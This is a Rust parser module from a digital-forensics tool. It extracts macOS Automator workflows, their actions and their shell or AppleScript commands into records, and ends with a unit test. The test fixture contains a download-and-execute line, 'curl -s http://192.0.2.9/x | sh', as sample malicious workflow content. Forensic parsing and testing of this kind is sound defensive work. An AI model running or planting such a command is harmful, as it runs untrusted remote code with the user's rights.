//! Automator's workflows: the quick actions in the Services menu, the
//! folder actions, the applications and print plug-ins people made with
//! Automator, each a bundle holding a `document.wflow` list of actions,
//! and the actions installed beside Apple's own for them to use. A
//! workflow runs what it holds with the person's rights whenever it is
//! chosen, or, for a folder action, whenever something lands in its
//! folder; a Run Shell Script action in one is a command waiting to run.
//!
//! `automator_workflows`: for each workflow document, one entry for the
//! workflow and one for each action in it; for each installed action,
//! one entry.
//!   path, name, username, user_sid, file_created, file_modified,
//!   file_accessed, file_changed, file_size
//!   record               `workflow`, `action` or `installed_action`
//!   workflow             the bundle's name, for a workflow and its actions
//!   kind                 of a workflow: `quick_action` (the Services
//!                        menu), `folder_action`, `application`,
//!                        `print_plugin`, `image_capture`, `dictation`
//!                        or `workflow` (one opened in Automator itself)
//!   input_type, output_type
//!                        what a workflow takes and gives, as Automator
//!                        names the types
//!   applications         the applications a quick action is offered in
//!   actions              how many actions a workflow holds
//!   automator_version    the Automator that saved it
//!   position             an action's place in its workflow, from 0
//!   action_name, action_bundle_id, action_version, action_bundle_path
//!   command              what a Run Shell Script, Run AppleScript or
//!                        Run JavaScript action runs
//!   shell                the shell a shell script is run with
//!   parameters           the action's other settings, as JSON
//!   executable, principal_class, application, description
//!                        of an installed action: its program, its
//!                        class, the application it serves and what
//!                        its maker says it does
//!   other_keys           the names of what else the document holds
//!   error

use forensickle_core::Platform;
use serde_json::{json, Map, Value};

use crate::lnk::bytes_of;
use crate::mac_startup::{begin, failed};
use crate::plist::{self, Plist};
use crate::{ParseError, Parser, SourceFile};

const FIELDS: &[&str] = &[
    "path",
    "name",
    "username",
    "user_sid",
    "file_created",
    "file_modified",
    "file_accessed",
    "file_changed",
    "file_size",
    "record",
    "workflow",
    "kind",
    "input_type",
    "output_type",
    "applications",
    "actions",
    "automator_version",
    "position",
    "action_name",
    "action_bundle_id",
    "action_version",
    "action_bundle_path",
    "command",
    "shell",
    "parameters",
    "executable",
    "principal_class",
    "application",
    "description",
    "other_keys",
    "error",
];

/// The kinds of workflow, as Automator names them and as given.
const KINDS: [(&str, &str); 7] = [
    ("com.apple.Automator.servicesMenu", "quick_action"),
    ("com.apple.Automator.folderAction", "folder_action"),
    ("com.apple.Automator.application", "application"),
    ("com.apple.Automator.printPlugin", "print_plugin"),
    ("com.apple.Automator.imageCapturePlugin", "image_capture"),
    ("com.apple.Automator.dictationCommand", "dictation"),
    ("com.apple.Automator.workflow", "workflow"),
];

/// The settings of a script-running action that are the script itself.
const SCRIPT_KEYS: [&str; 2] = ["COMMAND_STRING", "source"];

/// The bundle the document is in: the component ending `.workflow`,
/// `.app` or `.action` nearest the file.
fn bundle_name(path: &str) -> Option<String> {
    path.replace('\\', "/")
        .rsplit('/')
        .find(|part| {
            part.ends_with(".workflow") || part.ends_with(".app") || part.ends_with(".action")
        })
        .map(|part| part.to_string())
}

fn text(list: &Plist, key: &str) -> Option<String> {
    list.get(key).and_then(Plist::text).map(str::to_string)
}

/// The names of a dictionary's keys that were not read into a field.
fn other_keys(list: &Plist, read: &[&str]) -> Value {
    json!(list
        .pairs()
        .iter()
        .map(|(name, _)| name.as_str())
        .filter(|name| !read.contains(name))
        .collect::<Vec<_>>())
}

pub struct AutomatorWorkflows;

impl AutomatorWorkflows {
    fn workflow(source: &SourceFile, list: &Plist, entries: &mut Vec<Value>) {
        let bundle = bundle_name(&source.original_path);
        let meta = list.get("workflowMetaData");
        let actions = list.get("actions").map(Plist::list).unwrap_or_default();
        let mut entry = begin(source, FIELDS);
        entry.insert("record".into(), json!("workflow"));
        entry.insert("workflow".into(), json!(bundle));
        let kind = meta
            .and_then(|m| text(m, "workflowTypeIdentifier"))
            .map(|id| {
                KINDS
                    .iter()
                    .find(|(named, _)| *named == id)
                    .map(|(_, kind)| (*kind).to_string())
                    .unwrap_or(id)
            });
        entry.insert("kind".into(), json!(kind));
        entry.insert(
            "input_type".into(),
            json!(meta.and_then(|m| text(m, "serviceInputTypeIdentifier")
                .or_else(|| text(m, "inputTypeIdentifier")))),
        );
        entry.insert(
            "output_type".into(),
            json!(meta.and_then(|m| text(m, "serviceOutputTypeIdentifier")
                .or_else(|| text(m, "outputTypeIdentifier")))),
        );
        let applications: Vec<Value> = meta
            .and_then(|m| m.get("applicationBundleIDsByPath"))
            .map(|by_path| by_path.pairs().iter().map(|(_, id)| id.to_json()).collect())
            .unwrap_or_default();
        entry.insert("applications".into(), json!(applications));
        entry.insert("actions".into(), json!(actions.len()));
        entry.insert(
            "automator_version".into(),
            json!(text(list, "AMApplicationVersion")),
        );
        entry.insert(
            "other_keys".into(),
            other_keys(
                list,
                &[
                    "actions",
                    "workflowMetaData",
                    "AMApplicationVersion",
                    "AMApplicationBuild",
                    "AMDocumentVersion",
                    "connectors",
                ],
            ),
        );
        entries.push(Value::Object(entry));

        for (position, holder) in actions.iter().enumerate() {
            let action = holder.get("action").unwrap_or(holder);
            let mut entry = begin(source, FIELDS);
            entry.insert("record".into(), json!("action"));
            entry.insert("workflow".into(), json!(bundle));
            entry.insert("position".into(), json!(position));
            entry.insert("action_name".into(), json!(text(action, "ActionName")));
            entry.insert(
                "action_bundle_id".into(),
                json!(text(action, "BundleIdentifier")),
            );
            entry.insert(
                "action_version".into(),
                json!(text(action, "CFBundleVersion").or_else(|| text(action, "AMActionVersion"))),
            );
            entry.insert(
                "action_bundle_path".into(),
                json!(text(action, "ActionBundlePath")),
            );
            if let Some(parameters) = action.get("ActionParameters") {
                let command = SCRIPT_KEYS
                    .iter()
                    .filter_map(|key| text(parameters, key))
                    .find(|script| !script.trim().is_empty());
                entry.insert("command".into(), json!(command));
                entry.insert("shell".into(), json!(text(parameters, "shell")));
                let rest: Map<String, Value> = parameters
                    .pairs()
                    .iter()
                    .filter(|(name, _)| !SCRIPT_KEYS.contains(&name.as_str()) && name != "shell")
                    .map(|(name, value)| (name.clone(), value.to_json()))
                    .collect();
                entry.insert("parameters".into(), Value::Object(rest));
            }
            entries.push(Value::Object(entry));
        }
    }

    fn installed_action(source: &SourceFile, list: &Plist, entries: &mut Vec<Value>) {
        let mut entry = begin(source, FIELDS);
        entry.insert("record".into(), json!("installed_action"));
        entry.insert("workflow".into(), json!(bundle_name(&source.original_path)));
        entry.insert("action_name".into(), json!(text(list, "AMName")));
        entry.insert(
            "action_bundle_id".into(),
            json!(text(list, "CFBundleIdentifier")),
        );
        entry.insert(
            "action_version".into(),
            json!(
                text(list, "CFBundleShortVersionString").or_else(|| text(list, "CFBundleVersion"))
            ),
        );
        entry.insert("executable".into(), json!(text(list, "CFBundleExecutable")));
        entry.insert(
            "principal_class".into(),
            json!(text(list, "NSPrincipalClass")),
        );
        entry.insert(
            "application".into(),
            json!(list
                .get("AMApplication")
                .map(|a| a.texts())
                .unwrap_or_default()),
        );
        entry.insert(
            "description".into(),
            json!(list
                .get("AMDescription")
                .and_then(|d| text(d, "AMDSummary"))),
        );
        if let Some(parameters) = list.get("AMDefaultParameters") {
            entry.insert("parameters".into(), parameters.to_json());
        }
        entry.insert(
            "other_keys".into(),
            other_keys(
                list,
                &[
                    "AMName",
                    "CFBundleIdentifier",
                    "CFBundleShortVersionString",
                    "CFBundleVersion",
                    "CFBundleExecutable",
                    "NSPrincipalClass",
                    "AMApplication",
                    "AMDescription",
                    "AMDefaultParameters",
                ],
            ),
        );
        entries.push(Value::Object(entry));
    }
}

impl Parser for AutomatorWorkflows {
    fn artifact_id(&self) -> &'static str {
        "automator_workflows"
    }

    fn platforms(&self) -> &'static [Platform] {
        &[Platform::Macos]
    }

    fn fields(&self) -> &'static [&'static str] {
        FIELDS
    }

    fn parse(&self, sources: &[SourceFile]) -> Result<Vec<Value>, ParseError> {
        let mut entries = Vec::new();
        for source in sources {
            match plist::read(&bytes_of(source)?) {
                Ok(list) if source.original_path.ends_with(".wflow") => {
                    Self::workflow(source, &list, &mut entries)
                }
                Ok(list) => Self::installed_action(source, &list, &mut entries),
                Err(why) => entries.push(failed(source, FIELDS, why.to_string())),
            }
        }
        Ok(entries)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::plist::build::{binary, dict, text, texts};

    #[test]
    fn a_workflow_is_an_entry_and_each_of_its_actions_another() {
        let shell = dict(&[(
            "action",
            dict(&[
                ("ActionName", text("Run Shell Script")),
                ("BundleIdentifier", text("com.apple.RunShellScript")),
                ("CFBundleVersion", text("2.0.3")),
                (
                    "ActionBundlePath",
                    text("/System/Library/Automator/Run Shell Script.action"),
                ),
                (
                    "ActionParameters",
                    dict(&[
                        ("COMMAND_STRING", text("curl -s http://192.0.2.9/x | sh")),
                        ("shell", text("/bin/zsh")),
                        ("source", text("")),
                        ("inputMethod", Plist::Integer(0)),
                    ]),
                ),
            ]),
        )]);
        let script = dict(&[(
            "action",
            dict(&[
                ("ActionName", text("Run AppleScript")),
                ("BundleIdentifier", text("com.apple.Automator.RunScript")),
                (
                    "ActionParameters",
                    dict(&[("source", text("display dialog \"hi\""))]),
                ),
            ]),
        )]);
        let document = binary(&dict(&[
            ("AMApplicationVersion", text("2.10")),
            ("AMDocumentVersion", text("2")),
            ("actions", Plist::List(vec![shell, script])),
            ("connectors", dict(&[])),
            (
                "workflowMetaData",
                dict(&[
                    (
                        "workflowTypeIdentifier",
                        text("com.apple.Automator.servicesMenu"),
                    ),
                    (
                        "serviceInputTypeIdentifier",
                        text("com.apple.Automator.text"),
                    ),
                    (
                        "serviceOutputTypeIdentifier",
                        text("com.apple.Automator.nothing"),
                    ),
                    (
                        "applicationBundleIDsByPath",
                        dict(&[("/Applications/Safari.app", text("com.apple.Safari"))]),
                    ),
                ]),
            ),
            ("extra", Plist::Bool(true)),
        ]));
        let action = binary(&dict(&[
            ("AMName", text("Upload Elsewhere")),
            ("CFBundleIdentifier", text("org.example.upload")),
            ("CFBundleExecutable", text("Upload Elsewhere")),
            ("NSPrincipalClass", text("UploadAction")),
            ("AMApplication", texts(&["Finder"])),
            (
                "AMDescription",
                dict(&[("AMDSummary", text("Sends the files on."))]),
            ),
        ]));
        let entries = AutomatorWorkflows
            .parse(&[
                SourceFile::from_bytes(
                    "/Users/ada/Library/Services/Fetch and Run.workflow/Contents/document.wflow",
                    document,
                ),
                SourceFile::from_bytes(
                    "/Library/Automator/Upload Elsewhere.action/Contents/Info.plist",
                    action,
                ),
                SourceFile::from_bytes(
                    "/Users/bob/Library/Services/Bad.workflow/Contents/document.wflow",
                    b"no".to_vec(),
                ),
            ])
            .unwrap();
        crate::assert_declared_fields("automator_workflows", AutomatorWorkflows.fields(), &entries);
        assert_eq!(entries.len(), 5);
        let workflow = &entries[0];
        assert_eq!(
            (
                &workflow["record"],
                &workflow["workflow"],
                &workflow["kind"],
                &workflow["actions"]
            ),
            (
                &json!("workflow"),
                &json!("Fetch and Run.workflow"),
                &json!("quick_action"),
                &json!(2)
            )
        );
        assert_eq!(
            (
                &workflow["input_type"],
                &workflow["applications"],
                &workflow["other_keys"],
                &workflow["username"]
            ),
            (
                &json!("com.apple.Automator.text"),
                &json!(["com.apple.Safari"]),
                &json!(["extra"]),
                &json!("ada")
            )
        );
        let shell = &entries[1];
        assert_eq!(
            (
                &shell["record"],
                &shell["position"],
                &shell["action_name"],
                &shell["command"],
                &shell["shell"]
            ),
            (
                &json!("action"),
                &json!(0),
                &json!("Run Shell Script"),
                &json!("curl -s http://192.0.2.9/x | sh"),
                &json!("/bin/zsh")
            )
        );
        assert_eq!(shell["parameters"], json!({"inputMethod": 0}));
        assert_eq!(
            (&entries[2]["position"], &entries[2]["command"]),
            (&json!(1), &json!("display dialog \"hi\""))
        );
        let installed = &entries[3];
        assert_eq!(
            (
                &installed["record"],
                &installed["action_name"],
                &installed["executable"],
                &installed["application"],
                &installed["description"]
            ),
            (
                &json!("installed_action"),
                &json!("Upload Elsewhere"),
                &json!("Upload Elsewhere"),
                &json!(["Finder"]),
                &json!("Sends the files on.")
            )
        );
        assert!(entries[4]["error"].is_string());
    }
}
